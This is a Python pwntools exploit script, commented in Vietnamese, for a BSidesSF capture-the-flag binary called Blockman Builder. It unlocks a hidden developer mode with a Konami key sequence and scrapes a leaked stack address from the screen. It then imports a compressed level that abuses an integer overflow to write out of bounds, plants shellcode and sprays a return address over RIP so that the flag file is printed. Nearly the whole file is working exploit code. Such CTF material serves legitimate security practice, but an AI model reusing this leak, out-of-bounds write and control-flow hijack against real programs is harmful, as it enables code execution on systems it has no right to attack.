from pwn import *
import zlib
import base64
import re
import time

# --- CẤU HÌNH ---
exe_path = './bmb'
elf = context.binary = ELF(exe_path)
context.arch = 'amd64'

# Phím mũi tên chuẩn ncurses
UP    = b"\x1bOA"
DOWN  = b"\x1bOB"
RIGHT = b"\x1bOC"
LEFT  = b"\x1bOD"
ENTER = b"\n"

def start():
    if args.REMOTE:
        # Nhớ dùng lệnh: python check.py REMOTE để đánh server
        return remote('blockman-builder-1ecf087f.challenges.bsidessf.net', 1184)
    else:
        return process([exe_path], env={"LINES": "60", "COLUMNS": "120", "TERM": "xterm-256color"}, stdin=PTY)

def send_keys(keys, delay=0.1):
    for k in keys:
        if isinstance(k, str):
            io.send(k.encode())
        else:
            io.send(k)
        time.sleep(delay)

def pack_level(text_data):
    compressed = zlib.compress(text_data.encode())
    return base64.b64encode(compressed).decode()

# Hàm ép kiểu Unsigned -> Signed để lách lỗi sscanf %hhd
def s8(b):
    return b if b < 128 else b - 256

io = start()
time.sleep(1)

# --- BƯỚC 1: KÍCH HOẠT DEVELOPER MODE ---
log.info("Gửi mã Konami...")
konami =[UP, UP, DOWN, DOWN, LEFT, RIGHT, LEFT, RIGHT, ENTER]
send_keys(konami, 0.05)

# --- BƯỚC 2: LẤY ĐỊA CHỈ STACK ---
log.info("Vào Menu Build để lấy địa chỉ Stack...")
send_keys([DOWN, ENTER], 0.1)

time.sleep(1)
screen_data = io.recvrepeat(timeout=1).decode(errors='ignore')

match = re.search(r"world=0x([0-9a-f]+)", screen_data)
if not match:
    log.error("Không tìm thấy địa chỉ leak!")
    exit()

world_stack_ptr = int(match.group(1), 16)
log.success(f"World Buffer Address (Stack): {hex(world_stack_ptr)}")

send_keys([b"q"], 0.2)
time.sleep(0.5)

# --- BƯỚC 3: SHELLCODE ĐỌC FLAG VÀ OOB WRITE ---

# Đọc trực tiếp flag và in ra màn hình! Không thông qua /bin/sh
sc = shellcraft.cat('/home/ctf/flag.txt')
sc += shellcraft.exit(0)
shellcode = asm(sc)

# Nhảy thẳng vào vị trí đầu mảng world (world[0][0])
target_rip = p64(world_stack_ptr)

payload = "clear\n512\n0\n"

# Spray (rải thảm) từ offset 16400 đến 16500 để đè trúng RIP
spray_offsets = range(16400, 16500, 8)
total_write = len(shellcode) + len(spray_offsets) * 8
payload += f"{total_write}\n"

# 1. Ghi Shellcode vào đầu bộ nhớ world
for i, b in enumerate(shellcode):
    payload += f"{s8(b)},{i},0\n"

# 2. Ghi đè RIP bằng OOB Write & Integer Overflow
for offset in spray_offsets:
    for i in range(8):
        x_val = (offset + i) % 512
        y_actual = (offset + i) // 512
        
        # Phép thuật Integer Overflow: Vượt qua câu lệnh 'if (y < 32)'
        y_magic = y_actual - (1 << 55)
        
        payload += f"{s8(target_rip[i])},{x_val},{y_magic}\n"

# --- BƯỚC 4: THỰC THI QUA IMPORT ---
log.info("Vào Import Mode gửi Payload khai thác...")
send_keys([DOWN, DOWN, DOWN, ENTER], 0.1)
time.sleep(0.5)

io.sendline(pack_level(payload).encode())
io.sendline(b"") 
time.sleep(1)

log.info("Thoát Game (Exit) để kích hoạt Return Address...")
send_keys([UP, ENTER], 0.1)

log.success("Exploit Done! Flag của bạn sẽ hiện ra ngay bên dưới:")

# Hút sạch output (bao gồm cờ) và in ra màn hình
time.sleep(1)
flag_output = io.recvrepeat(timeout=2).decode(errors='ignore')

# Tìm và in ra các dòng có chứa flag
print("-" * 50)
print(flag_output)
print("-" * 50)